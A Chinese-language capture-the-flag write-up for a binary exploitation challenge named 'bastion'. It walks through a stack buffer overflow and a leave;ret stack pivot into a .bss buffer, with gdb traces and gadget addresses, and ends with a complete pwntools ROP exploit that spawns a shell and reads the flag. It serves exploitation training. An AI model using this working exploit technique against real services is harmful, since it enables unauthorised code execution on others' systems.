# bastion 题解

程序只允许 `whoami` 和 `ls`，但拦截白名单不是重点。`copy_to_stack` 把 0x30 字节拷进 0x20 字节的栈缓冲区，返回地址被覆盖；ROP 链放不进这段栈空间，只能挪到别处执行。

```
$ checksec --file=bastion
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

二进制没 strip，函数名还在；No PIE 也让地址固定。GOT 是只读的，所以后面把链放进可写的 `cmd`，不碰 GOT。

启动时显示：

```
10.0.3.17  (last login: 2015-08-21)
白名单命令: whoami, ls

$
```

`whoami` 能执行；直接输入 `cat /flag` 会被拒绝。

![checksec](images/01-checksec.png)

*图 1：Full RELRO*

`run_command` 负责串起几步操作，真正把数据拷出界的是 `copy_to_stack`：

![run_command](images/02-runcommand-ghidra.png)

*图 2：Ghidra 里 run_command，打印、读入、复制、日志、分发都是独立的函数*

```
$ gdb -q ./bastion
pwndbg> disassemble copy_to_stack
Dump of assembler code for function copy_to_stack:
   0x00000000004014a9 <+0>:	push   rbp
   0x00000000004014aa <+1>:	mov    rbp,rsp
   0x00000000004014ad <+4>:	sub    rsp,0x10
   0x00000000004014b1 <+8>:	mov    QWORD PTR [rbp-0x8],rdi
   0x00000000004014b5 <+12>:	mov    rax,QWORD PTR [rbp-0x8]
   0x00000000004014b9 <+16>:	mov    edx,0x30
   0x00000000004014be <+21>:	lea    rcx,[rip+0x3b7b]        # 0x405040 <cmd>
   0x00000000004014c5 <+28>:	mov    rsi,rcx
   0x00000000004014c8 <+31>:	mov    rdi,rax
   0x00000000004014cb <+34>:	call   0x401080 <memcpy@plt>
   0x00000000004014d0 <+39>:	nop
   0x00000000004014d1 <+40>:	leave
   0x00000000004014d2 <+41>:	ret
End of assembler dump.
```

`buf` 在 `run_command` 的 `rbp-0x20`，只有 `0x20` 字节，`copy_to_stack` 却拷 `0x30`：

```
buf[0x20] | saved rbp | saved ret
0x00~0x20 | 0x20~0x28 | 0x28~0x30
```

0x30 字节正好覆盖到返回地址，留给栈上的只有这两个槽；完整链得留在 `cmd` 里。

`leave` 就是 `mov rsp, rbp; pop rbp`。`run_command` 的尾声是 `leave; ret`，saved rbp 和 saved ret 都在我们手里，把这两个槽填成：

```
saved rbp = cmd + 0x28
saved ret = leave; ret
```

函数尾声第一次执行 `leave; ret` 时，`rbp` 被我们设成 `cmd+0x28`，返回地址则跳到 `leave; ret` gadget。第二次 `leave` 把 `rsp` 设到 `cmd+0x28`，`pop rbp` 消耗这个位置的 qword，随后 `ret` 从 `cmd+0x30` 取出第一个 ROP gadget。到这里，栈就从原来的栈帧挪进 `.bss` 了。

gdb 里断在 `leave`（`b *0x401512`）单步一遍：

```
before leave  rbp=0x7fffffffe5f0 rsp=0x7fffffffe5d0
0x7fffffffe5f0: 0x0000000000405068  0x0000000000401512
after  leave  rbp=0x405068 rsp=0x7fffffffe5f8
after  ret    rip=0x401512 rsp=0x7fffffffe600
after  leave2 rbp=0x401512 rsp=0x405070
after  ret2   rip=0x401186 rsp=0x405078
```

`0x405068` 是 `cmd+0x28`，`0x405070` 是 `cmd+0x30`，`0x401186` 是第一个 gadget。

![pivot](images/03-pivot.png)

*图 3：两次 leave，rsp 从栈跳到 0x405070*

剩下的 gadget 地址：

```
$ ROPgadget --binary bastion | grep -E 'pop rdi|pop rsi|pop rdx|leave'
0x0000000000401512 : leave ; ret
0x0000000000401186 : pop rdi ; ret
0x0000000000401192 : pop rdx ; ret
0x000000000040118b : pop rsi ; pop r15 ; ret
```

`cmd` 和需要调用的 PLT 地址可以在 gdb 里确认：

```
pwndbg> p &cmd
$1 = (<data variable, no debug info> *) 0x405040 <cmd>
pwndbg> p system
$2 = {<text variable, no debug info>} 0x401050 <system@plt>
pwndbg> p read
$3 = {<text variable, no debug info>} 0x401070 <read@plt>
```

程序里没有 `/bin/sh`（`strings bastion | grep /bin/sh` 没有输出）。链用 `read` 把它写到 `cmd+0x90`；ROP 链到 `cmd+0x88` 结束，这个位置刚好空着。

![gadget](images/04-gadget.png)

*图 4：gadget 和 leave; ret*

`cmd` 里的数据按这个顺序排：

```
0x00-0x20  b'A' * 0x20
0x20-0x28  p64(cmd + 0x28)        saved rbp
0x28-0x30  p64(leave_ret)         saved ret
0x30-0x38  pop rdi ; ret
0x38-0x40  0
0x40-0x48  pop rsi ; pop r15 ; ret
0x48-0x50  cmd + 0x90
0x50-0x58  0
0x58-0x60  pop rdx ; ret
0x60-0x68  0x10
0x68-0x70  read@plt               read(0, cmd+0x90, 0x10)
0x70-0x78  pop rdi ; ret
0x78-0x80  cmd + 0x90
0x80-0x88  system@plt             system(cmd+0x90)
```

`system` 入口时 `rsp` 是 `cmd+0x88`，按 x86-64 ABI 对齐，不用再加一个 `ret`。

迁移后 `rsp` 落在 `cmd` 附近，`system` 还要在它下面使用一段栈空间。`cmd` 前面是 4KB 日志缓冲（`0x404040`–`0x405040`），足够留给 `system`；如果下面只有几十字节的可写区域，调用就会崩。

编译时加了 `-Wl,-z,now`，PLT 在启动时就完成绑定，避免第一次调用时的解析过程占用迁移后的栈空间。

要分两次发数据：先发 ROP payload；链里的 `read` 到达后，再发 `/bin/sh\x00`。

```python
io.send(payload)           # 不带换行
sleep(0.3)
io.send(b"/bin/sh\x00")    # 手动补 \x00
sleep(0.3)
io.sendline(b"cat /flag")
```

`/bin/sh` 后面的 `\x00` 必须自己加，链里的 `read` 不会帮你补。

完整 exp：

```python
#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
elf = ELF('./bastion', checksec=False)
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./bastion')

CMD = 0x405040
SCRATCH = CMD + 0x90
POP_RDI, POP_RSI_R15, POP_RDX, LEAVE = 0x401186, 0x40118b, 0x401192, 0x401512

p.recvuntil(b'$ ')

# 0x20 填满 buf，saved rbp 指向 cmd+0x28，saved ret 换成 leave;ret
payload = b'A' * 0x20 + p64(CMD + 0x28) + p64(LEAVE)
payload += p64(POP_RDI) + p64(0)
payload += p64(POP_RSI_R15) + p64(SCRATCH) + p64(0)
payload += p64(POP_RDX) + p64(0x10)
payload += p64(elf.plt['read'])
payload += p64(POP_RDI) + p64(SCRATCH)
payload += p64(elf.plt['system'])

p.send(payload)
sleep(0.3)
p.send(b'/bin/sh\x00')
sleep(0.3)
p.sendline(b'cat /flag')

print(p.recvall(timeout=3).decode(errors='replace'), end='')
```

运行结果：

```
$ python3 solve.py
...
bash: 命令不在白名单内
# TODO: 白名单该更新了 —— 运维老张
flag{local_test_flag}
```

白名单提示仍会出现，因为输入不是 `whoami` 或 `ls`。打印提示后函数返回，覆盖好的返回地址才让控制流进入栈迁移。

![getshell](images/05-getshell.png)

*图 5：迁到 cmd 之后拿到 shell*
